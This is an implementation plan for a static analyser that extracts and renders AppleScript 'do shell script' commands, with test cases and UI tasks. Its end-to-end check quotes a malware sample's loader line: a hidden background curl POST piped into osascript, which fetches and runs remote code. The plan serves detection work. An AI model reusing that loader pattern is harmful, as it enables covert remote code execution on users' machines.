# Shell Sinks Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** List every `do shell script` as one rendered command line, with unproven parts shown as `⟨expression⟩`, in JSON, Markdown, and the web UI.

**Architecture:** A new engine pass `shell-sinks.ts` walks source lines with the same conservative straight-line environment rules as `transform.ts`. It evaluates each sink argument symbolically into text and dynamic parts. `analyzeSource` adds `shellSinks` to the report (schema 1.3). The CLI formats and the web page render that field.

**Tech Stack:** TypeScript, node:test via tsx, npm workspaces.

**Spec:** `docs/design/2026-12-14-shell-sinks.md`

## Global Constraints

- `schemaVersion` becomes `"1.3"` everywhere (types, analyze, tests, README).
- Placeholder form: `⟨` + compacted expression (whitespace runs → one space, cut to 120 chars with `…`) + `⟩`.
- Limits: 512 sinks; 8,000 chars per command or stored value (then `truncated: true`); 256 parts; depth 32.
- Every sink has `execution: "unknown"`. Nothing is executed.
- Web text is inserted as DOM text only (the test harness throws on `innerHTML`).

## Review Focus

- A variable reassigned inside an `if`/`repeat` must not leak its earlier value past the block line. Test: `forgets values at block boundaries`.
- A property assigned anywhere (`set P to`, `copy … to P`) must not be treated as a constant. Test: `does not treat a reassigned property as constant`.
- A handler parameter with the same name as a property shadows it. Test: `handler parameter shadows a property`.
- A sink inside a comment or a multi-line string is not listed. Test: `ignores do shell script in comments`.
- A multi-line sink (`&` or `¬` at line end) yields one sink. Test: `joins a continued sink argument`.

---

### Task 1: Engine pass `extractShellSinks`

**Files:**
- Create: `packages/engine/src/shell-sinks.ts`
- Modify: `packages/engine/src/transform.ts` (export `shellPrefix`, `shellContinues`, `stripShellTrivia`, `nonCodeLineStarts`)
- Modify: `packages/engine/src/target-manifests.ts` (export `concatParts`, `unwrap`, `trimRange`, `Range`)
- Modify: `packages/engine/src/types.ts`, `packages/engine/src/analyze.ts`
- Test: `packages/engine/test/shell-sinks.test.ts`, update `packages/engine/test/analyze.test.ts` (schema 1.3, `shellSinks: []`)

**Interfaces:**
- Produces: `extractShellSinks(source: string): ShellSink[]`. Types `ShellSinkPart`, `ShellSink` as in the spec, exported from `analyze.ts`. `AnalysisResult.shellSinks: ShellSink[]`, placed after `targetManifests`.

- [ ] **Step 1: Write failing tests** in `shell-sinks.test.ts`, each asserting on `analyzeSource(src).shellSinks`:
  - `renders a static sink as proven`: `do shell script ("wh" & "oami")` → `[{ status:"proven", command:"whoami", parts:[{kind:"text",value:"whoami"}], execution:"unknown", truncated:false, span }]`, with span line 1.
  - `propagates a partially dynamic local`: `set u to "https://" & host & "/"` then `do shell script "curl " & quoted form of u` → command `curl 'https://⟨host⟩/'`, status `symbolic`.
  - `uses a never-assigned property inside a handler`: `property k : "abc"` + `on f()` + `do shell script "echo " & k` + `end f` → `echo abc`, `proven`.
  - `does not treat a reassigned property as constant`: as above plus `set k to x` elsewhere → `echo ⟨k⟩`.
  - `handler parameter shadows a property`: `on f(k)` → `echo ⟨k⟩`.
  - `forgets values at block boundaries`: `set c to "a"` / `if z then` / `do shell script c` → `⟨c⟩`, status `unknown`.
  - `result of do shell script is unknown`: `set r to do shell script "id"` / `do shell script "echo " & r` → second command `echo ⟨r⟩`.
  - `exact shell quoting for a static quoted form`: `do shell script "echo " & quoted form of "a'b"` → `echo 'a'\''b'`.
  - `maps space and quote constants`: `do shell script "a" & space & quote` → `a "`.
  - `ignores do shell script in comments`: `-- do shell script "x"` and `(* do shell script "y" *)` → `[]`.
  - `joins a continued sink argument`: `do shell script "a" & ¬` / `"b"` → one sink `ab`.
  - `compacts and truncates a long dynamic expression`: dynamic expression of 200 chars → expression length ≤ 121, ends with `…`.

- [ ] **Step 2: Run** `npm --prefix <wt>/packages/engine test` → FAIL (module missing).

- [ ] **Step 3: Implement** `shell-sinks.ts`:
  - Symbolic evaluation, in order: top-level `&` split (`concatParts`); `unwrap`; `evaluateExpression` static; constants (`space`→" ", `tab`→"\t", `return`→"\r", `linefeed`→"\n", `quote`→`"`); identifier → env, then constant property; `quoted form of X` (static → `'…'` with `'` → `'\''`; symbolic → `'` + parts + `'`); otherwise dynamic. Merge adjacent text parts.
  - Line walk: skip `nonCodeLineStarts` lines. Track handler params plus `local`/`global` names (from `on name(a, b)` / `to name(...)` lines and `local`/`global` declarations), cleared at `end <handler>`. On a sink line, evaluate the argument (continued with `shellContinues`, cleaned with `stripShellTrivia`) **before** applying the line's own `set`. Env-clear rules copied from `transformSource` (block keywords; unparseable `set`/`copy`). `set x to …do shell script…` → delete x. Store a value only if it has a text part.
  - Constant properties: `property P : expr` (or `property P: expr`) declared once with a static value. P must never appear in the target of any `set … to` (text before the first top-level ` to `) or `copy … to` (text after the last ` to `).
  - Status: all text → `proven`; no text → `unknown`; else `symbolic`.

- [ ] **Step 4: Wire** `analyzeSource` (`schemaVersion: "1.3"`, `shellSinks: extractShellSinks(source)`), update types, fix `analyze.test.ts` expectations. Run engine tests → PASS.

- [ ] **Step 5: Commit** `feat(engine): list shell sinks with symbolic commands`.

### Task 2: Markdown and CLI JSON

**Files:**
- Modify: `packages/cli/src/format.ts`
- Test: `packages/cli/test/format.test.ts`, `packages/cli/test/main.test.ts` (schema strings)

**Interfaces:**
- Consumes: `AnalysisResult.shellSinks`.

- [ ] **Step 1: Failing tests:**
  - `lists shell commands before the reconstructed source`: section `## Shell commands` appears before `## Reconstructed source`. It contains `- Line 1 · symbolic` and a fenced `curl '⟨host⟩'`.
  - `fences hostile shell command text`: uses the existing `block` helper; a command containing triple backticks stays inside the fence.
  - `omits the section when there are no sinks`.
- [ ] **Step 2: Run** → FAIL.
- [ ] **Step 3: Implement** the section. Intro line: "Commands in source order; execution unknown. ⟨…⟩ marks a part Yopo could not prove."
- [ ] **Step 4: Run** CLI tests → PASS. The only failure left is the pre-existing manifest-fence test.
- [ ] **Step 5: Commit** `feat(cli): show shell commands in markdown report`.

### Task 3: Web UI section

**Files:**
- Modify: `packages/cli/src/web-page.ts` (markup, `pt`/`en` strings `sinkTitle`, `sinkText`, `proven`, `symbolic`, `unknown`, and `showSinks(items)`)
- Test: `packages/cli/test/web-page.test.ts`, `packages/cli/test/web-page-markup.test.ts`

**Interfaces:**
- Consumes: `result.shellSinks` from the `/api/analyze` JSON.

- [ ] **Step 1: Failing tests:**
  - `renders shell sinks with dynamic parts marked`: the `sinks` container has one item. The item's code child has a text child `curl ` and a child with class `dyn` and text `⟨host⟩`.
  - `selects the sink argument in the source`: clicking the line button sets the source selection to the sink span offsets.
  - `hides the sink section when empty`.
  - The markup test passes once the elements exist (it checks every requested id).
- [ ] **Step 2: Run** → FAIL.
- [ ] **Step 3: Implement.** The section sits after the stats with id `sink-section` and container `sinks`. Translated titles: "Comandos shell" / "Shell commands". Text: "Em ordem de origem; a execução é desconhecida. ⟨…⟩ marca o que o Yopo não conseguiu provar." / "In source order; execution unknown. ⟨…⟩ marks what Yopo could not prove." Add a `.dyn` style.
- [ ] **Step 4: Run** → PASS.
- [ ] **Step 5: Commit** `feat(web): show shell commands section`.

### Task 4: Docs and end-to-end check

**Files:**
- Modify: `README.md` (schema 1.3, `shellSinks` paragraph)

- [ ] **Step 1:** Update README.
- [ ] **Step 2:** Build, then run the CLI on the Polygon sample (scratchpad). Check that:
  - there are 16 sinks;
  - the runloader line is `nohup sh -c 'curl … -X POST '⟨__CeFUmBbcX9f⟩' -d 'txid=1d643cf40238ce06b87ad2627508ec4a&smodule' | osascript' > /dev/null 2>&1 < /dev/null &`;
  - the four task branches are distinct (`smodule`, `lmodule`, `ledger`, `shell`).
- [ ] **Step 3:** Open `yopo web` in the browser pane, analyze the sample, and screenshot the section.
- [ ] **Step 4: Commit** `docs: describe shell sinks in README`.
